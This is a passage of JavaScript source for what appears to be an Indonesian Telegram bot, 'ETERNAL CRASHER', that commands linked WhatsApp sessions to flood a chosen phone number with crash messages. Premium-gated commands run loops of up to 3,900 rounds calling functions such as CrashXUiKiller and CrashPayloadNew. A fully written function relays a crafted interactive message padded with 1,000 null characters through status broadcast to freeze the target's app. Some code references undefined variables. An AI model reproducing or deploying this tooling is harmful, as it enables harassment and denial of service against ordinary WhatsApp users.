    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "❌ Tidak ada bot WhatsApp yang aktif. Gunakan /addbot terlebih dahulu.");
    }

    const lastUsage = cooldowns.get(userId);
    if (lastUsage && now - lastUsage < COOLDOWN_TIME) {
      const remainingTime = Math.ceil((COOLDOWN_TIME - (now - lastUsage)) / 1000);
      return bot.sendMessage(chatId, `⏱️ Tunggu ${remainingTime} detik sebelum menggunakan perintah ini lagi.`);
    }

    cooldowns.set(userId, now);
          //ganti link foto dibawah sesuai kebutuhan
    const statusMessage = await bot.sendPhoto(chatId, "https://files.catbox.moe/aht66i.jpg", {
      caption: `
「 SENDING BUG 」
 ◇ Time : ${dateTime()}
 ◇ Creator : @XangelXy
 ◇ Command : ᴇᴛᴇʀɴᴀʟᴅʀᴀɪɴ
 ◇ Target : ${formattedNumber}`,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [
            { 
              text: "「 𝐄𝐭𝐞𝐫𝐧𝐚𝐥 𝐂𝐡𝐞𝐜𝐤 」",
              url: `https://wa.me/${formattedNumber}` // Direct link to the target's WhatsApp
            },
          ],
        ],
      },
    });
    ;

    let successCount = 0;
    let failCount = 0;

    for (const [botNum, sock] of sessions.entries()) {
      try {
        await sickproto(sock, jid);
        successCount++;
      } catch (err) {
        console.error(`Error in bot ${botNum}:`, err.message);
        failCount++;
      }
    }
  } catch (error) {
    console.error("invisiblevip ERROR:", error);
    await bot.sendMessage(chatId, `❌ Terjadi kesalahan: ${error.message}`);
  }
});


bot.onText(/\/eterblank(?:\s+(\d+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const COOLDOWN_TIME = settings.cooldown * 1000;
  const now = Date.now();

  try {
    if (!isPremium(userId) && !isSupervip(userId)) {
      return bot.sendMessage(chatId, "❌ Anda Tidak Memiliki Akses!", { parse_mode: "Markdown" });
    }

    const inputNumber = match[1];
    if (!inputNumber) {
      return bot.sendMessage(chatId, "❗️Example : /eterblank 62xxx", { parse_mode: "Markdown" });
    }

    const formattedNumber = inputNumber.replace(/[^0-9]/g, "");
    const jid = `${formattedNumber}@s.whatsapp.net`;

    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "❌ Tidak ada bot WhatsApp yang aktif. Gunakan /addbot terlebih dahulu.");
    }

    const lastUsage = cooldowns.get(userId);
    if (lastUsage && now - lastUsage < COOLDOWN_TIME) {
      const remainingTime = Math.ceil((COOLDOWN_TIME - (now - lastUsage)) / 1000);
      return bot.sendMessage(chatId, `⏱️ Tunggu ${remainingTime} detik sebelum menggunakan perintah ini lagi.`);
    }

    cooldowns.set(userId, now);
          //ganti link foto dibawah sesuai kebutuhan
    const statusMessage = await bot.sendPhoto(chatId, "https://files.catbox.moe/aht66i.jpg", {
      caption: `
「 SENDING BUG 」
 ◇ Time : ${dateTime()}
 ◇ Creator : @XangelXy
 ◇ Command : ᴇᴛᴇʀʙʟᴀɴᴋ
 ◇ Target : ${formattedNumber}`,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [
            { 
              text: "「 𝐄𝐭𝐞𝐫𝐧𝐚𝐥 𝐂𝐡𝐞𝐜𝐤 」",
              url: `https://wa.me/${formattedNumber}` // Direct link to the target's WhatsApp
            },
          ],
        ],
      },
    });
    ;

    let successCount = 0;
    let failCount = 0;

    for (const [botNum, sock] of sessions.entries()) {
      try {
        await sickui(sock, jid);
        successCount++;
      } catch (err) {
        console.error(`Error in bot ${botNum}:`, err.message);
        failCount++;
      }
    }
  } catch (error) {
    console.error("uisystem ERROR:", error);
    await bot.sendMessage(chatId, `❌ Terjadi kesalahan: ${error.message}`);
  }
});

bot.onText(/\/eternaldelay(?:\s+(\d+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const COOLDOWN_TIME = settings.cooldown * 1000;
  const now = Date.now();

  try {
    if (!isPremium(userId) && !isSupervip(userId)) {
      return bot.sendMessage(chatId, "❌ Anda Tidak Memiliki Akses!", { parse_mode: "Markdown" });
    }

    const inputNumber = match[1];
    if (!inputNumber) {
      return bot.sendMessage(chatId, "❗️Example : /eternaldelay 62xxx", { parse_mode: "Markdown" });
    }

    const formattedNumber = inputNumber.replace(/[^0-9]/g, "");
    const jid = `${formattedNumber}@s.whatsapp.net`;

    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "❌ Tidak ada bot WhatsApp yang aktif. Gunakan /addbot terlebih dahulu.");
    }

    const lastUsage = cooldowns.get(userId);
    if (lastUsage && now - lastUsage < COOLDOWN_TIME) {
      const remainingTime = Math.ceil((COOLDOWN_TIME - (now - lastUsage)) / 1000);
      return bot.sendMessage(chatId, `⏱️ Tunggu ${remainingTime} detik sebelum menggunakan perintah ini lagi.`);
    }

    cooldowns.set(userId, now);
          //ganti link foto dibawah sesuai kebutuhan
    const statusMessage = await bot.sendPhoto(chatId, "https://files.catbox.moe/aht66i.jpg", {
      caption: `
「 SENDING BUG 」
 ◇ Time : ${dateTime()}
 ◇ Creator : @XangelXy
 ◇ Command : ᴇᴛᴇʀɴᴀʟᴅᴇʟᴀʏ
 ◇ Target : ${formattedNumber}`,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [
            { 
              text: "「 𝐄𝐭𝐞𝐫𝐧𝐚𝐥 𝐂𝐡𝐞𝐜𝐤 」",
              url: `https://wa.me/${formattedNumber}` // Direct link to the target's WhatsApp
            },
          ],
        ],
      },
    });
    ;

    let successCount = 0;
    let failCount = 0;

    for (const [botNum, sock] of sessions.entries()) {
      try {
        await trasher(sock, jid);
        successCount++;
      } catch (err) {
        console.error(`Error in bot ${botNum}:`, err.message);
        failCount++;
      }
    }
  } catch (error) {
    console.error("TRASHER ERROR:", error);
    await bot.sendMessage(chatId, `❌ Terjadi kesalahan: ${error.message}`);
  }
});


// !! [ COMBO FUNCTION SECTION ] !!
// jid itu target
// sock itu nomer bot

//delay function
async function VtxDelayInvisble(sock, jid) {
  try {
    let msg = await generateWAMessageFromContent(
      target,
      {
        viewOnceMessage: {
          message: {
            interactiveResponseMessage: {
              body: {
                text: "Bg Lu Kenal GyzenLyoraa Ga?..",
                format: "",
              },
              nativeFlowResponseMessage: {
                name: "call_permission_request",
                paramsJson: "\u0000".repeat(1000),
                version: 3,
              },
              contextInfo: {
                mentionedJid: [target],
                externalAdReply: {
                  quotedAd: {
                    advertiserName: "../GyzenLyoraa.",
                    mediaType: "IMAGE",
                    jpegThumbnail: "",
                    caption: "Vortunix delay invisible",
                  },
                  placeholderKey: {
                    remoteJid: "0s.whatsapp.net",
                    fromMe: false,
                    id: "ABCDEF1234567890",
                  },
                },
              },
            },
          },
        },
      },
      {
        userJid: target,
        quoted: null,
      }
    );

    try {
      await sock.relayMessage("status@broadcast", msg.message, {
        messageId: msg.key.id,
        statusJidList: [target],
        additionalNodes: [
          {
            tag: "meta",
            attrs: {},
            content: [
              {
                tag: "mentioned_users",
                attrs: {},
                content: [
                  {
                    tag: "to",
                    attrs: { jid: target },
                    content: undefined,
                  },
                ],
              },
            ],
          },
        ],
      });
    } catch (error) {
      console.error(chalk.red(`Error relaying message: ${error}`));
    }

    await new Promise((resolve) => setTimeout(resolve, 3000));

    if (mention) {
      try {
        await sock.relayMessage(
          target,
          {
            statusMentionMessage: {
              message: {
                protocolMessage: {
                  key: msg.key,
                  type: 25,
                },
              },
            },
          },
          {}
        );
      } catch (error) {
        console.error(chalk.red(`Error sending mention: ${error}`));
      }
    }

    console.log(chalk.green(`Delay Invisible sukses untuk ${target}`));
  } catch (error) {
    console.error(chalk.red(`Error..: ${error}`));
  }
}


//proto function
async function sickproto(sock, jid) {
  if (!sock.user) throw new Error("Bot tidak aktif.");

  console.log(chalk.green(`STARTING PROTO ${jid}`));

  for (let i = 1; i <= 3900; i++) {
    if (!sock.user) break;

    console.log(chalk.red.bold(`PROTO SEND TO ${jid}`));

    await safeExec("protocol5", () => protocol5(sock, jid, true));
    await safeExec("protocol5", () => protocol5(sock, jid, true));
    await safeExec("InVisibleX", () => InVisibleX(sock, jid, true));
    await delay(400);
    await safeExec("xatanicaldelayv2", () => xatanicaldelayv2(sock, jid, true));
    await safeExec("protocol5", () => protocol5(sock, jid, true));
    await safeExec("xatanicaldelayv2", () => xatanicaldelayv2(sock, jid, true));
    await delay(400);
    await safeExec("btnStatus", () => btnStatus(sock, jid, true));
    await safeExec("btnStatus", () => btnStatus(sock, jid, true));
    await safeExec("btnStatus", () => btnStatus(sock, jid, true));
    await delay(2000);
  }

  console.log(`Selesai PROTO ke ${jid} oleh ${sock.user.id}`);
}


//ui function
async function sickui(sock, jid) {
  if (!sock.user) throw new Error("Bot tidak aktif.");

  console.log(chalk.green(`STARTING UI ${jid}`));

  for (let i = 1; i <= 3900; i++) {
    if (!sock.user) break;

    console.log(chalk.red.bold(`uisystem SENDING TO ${jid}`));
    await safeExec("xatanicaldelayv2", () => xatanicaldelayv2(sock, jid, true));
    await safeExec("BetaUI", () => BetaUI(sock, jid));
    await safeExec("CrashXUiKiller", () => CrashXUiKiller(sock, jid));
    await delay(200);
    await safeExec("CrashXUiKiller", () => CrashXUiKiller(sock, jid));
    await safeExec("systemUi", () => systemUi(sock, jid));
    await safeExec("CrashXUiKiller", () => CrashXUiKiller(sock, jid));
    await delay(400);
     await safeExec("NewsletterZap", () => NewsletterZap(sock, jid));
    await safeExec("systemUi", () => systemUi(sock, jid));
    await safeExec("NewsletterZap", () => NewsletterZap(sock, jid));
    await delay(400);
    await safeExec("BetaUI", () => BetaUI(sock, jid));
    await safeExec("systemUi", () => systemUi(sock, jid));
    await safeExec("VampDelayCrash", () => VampDelayCrash(sock, jid));
    await delay(2000);
  }

  console.log(`Selesai uisystem ke ${jid} oleh ${sock.user.id}`);
}

//trasher function
async function trasher(sock, jid) {
  if (!sock.user) throw new Error("Bot tidak aktif.");

  console.log(chalk.green(`STARTING TRASHER ${jid}`));

  for (let i = 1; i <= 3900; i++) {
    if (!sock.user) break;

    console.log(chalk.red.bold(`TRASHER SENDING TO ${jid}`));
    await safeExec("CursorimgDoc", () => CursorimgDoc(sock, jid));
    await safeExec("BetaUI", () => BetaUI(sock, jid));
    await safeExec("CursorimgDoc", () => CursorimgDoc(sock, jid));
    await safeExec("CrashXUiKiller", () => CrashXUiKiller(sock, jid));
    await safeExec("StxCuiSh", () => StxCuiSh(sock, jid));
    await safeExec("CrashXUiKiller", () => CrashXUiKiller(sock, jid));
    await delay(400);
    await safeExec("CrashPayloadNew", () => CrashPayloadNew(sock, jid));
    await safeExec("CrashPayloadNew", () => CrashPayloadNew(sock, jid));
    await safeExec("CrashPayloadNew", () => CrashPayloadNew(sock, jid));
    await safeExec("crashUiV5", () => crashUiV5(sock, jid));
    await safeExec("StxCuiSh", () => StxCuiSh(sock, jid));
    await safeExec("crashUiV5", () => crashUiV5(sock, jid));
    await delay(400);
     await safeExec("splashpayment", () => splashpayment(sock, jid));
     await safeExec("BetaUI", () => BetaUI(sock, jid));
    await safeExec("splashpayment", () => splashpayment(sock, jid));
    await safeExec("NewsletterZap", () => NewsletterZap(sock, jid));
    await delay(400);
    await safeExec("VampDelayCrash", () => VampDelayCrash(sock, jid));
    await safeExec("VampDelayCrash", () => VampDelayCrash(sock, jid));
    await safeExec("VampDelayCrash", () => VampDelayCrash(sock, jid));
    await delay(2000);
  }

  console.log(`Selesai TRASHER ke ${jid} oleh ${sock.user.id}`);
}

// Utility untuk eksekusi aman !! JANGAN DI GANTI KALO GA NGERTI !!
async function safeExec(label, func) {
  try {
    await func();
  } catch (err) {
    console.error(`Error saat ${label}:`, err.message);
  }
}

// Delay helper !! JANGAN DI HAPUS !!
function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

    console.clear();
    console.log(chalk.bold.red("\nETERNAL CRASHER"));
    console.log(chalk.bold.white("DEVELOPER: @XangelXy"));
    console.log(chalk.bold.white("VERSION: 1.0"));
    console.log(chalk.bold.white("Sc Free: ") + chalk.bold.green("YES"));
    console.log(chalk.bold.white("STATUS: ") + chalk.bold.green("ONLINE\n\n"));
    console.log(chalk.bold.yellow("Tunggu Update Berikutnya Bakal Gw Share Free Terus"));